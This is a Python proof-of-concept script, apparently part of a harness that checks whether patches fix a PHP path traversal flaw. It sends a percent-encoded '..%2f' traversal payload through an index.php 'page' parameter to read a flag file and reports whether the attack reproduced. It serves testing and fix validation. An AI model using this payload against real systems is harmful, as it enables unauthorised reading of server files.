"""Variant (class: path traversal / local file include, CWE-22) - URL-encoded traversal.

Same sink and entry point as the PoC, but the ``../`` separators are percent-encoded (``..%2f``).
The PHP server URL-decodes the query value before it reaches ``$_GET['page']``, so on the
unfiltered upstream the decoded ``../../..`` climbs out of the web root and reads the flag (this
variant reproduces on the vulnerable build). A naive ``str_replace('../', '')`` blocklist fix runs
on the already-decoded value and strips the sequence, so this variant is blocked by that bad fix -
it is a genuine, upstream-reproducing second technique that a correct allowlist fix also stops. (The
PoC's absolute path, which contains no ``../``, is the payload that survives the blocklist bad fix
at F2.)

Contract: as ``poc_target.py``.
"""
import os
import sys
import urllib.error
import urllib.request

flag = os.environ["ARES_RUN_FLAG"]
base = sys.argv[1].rstrip("/")

# Pre-encoded: the server decodes %2f -> "/", giving ../../../../../../root/flag.txt at the sink.
# Not passed through urllib.parse.quote (that would double-encode the % signs).
PAYLOAD = "..%2f..%2f..%2f..%2f..%2f..%2froot/flag.txt"

url = base + "/index.php?page=" + PAYLOAD
try:
    body = urllib.request.urlopen(url, timeout=25).read().decode("utf-8", "replace")  # noqa: S310
except urllib.error.HTTPError as exc:
    body = exc.read().decode("utf-8", "replace")
except Exception:  # noqa: BLE001
    print("inconclusive")
    sys.exit(2)

if flag in body:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
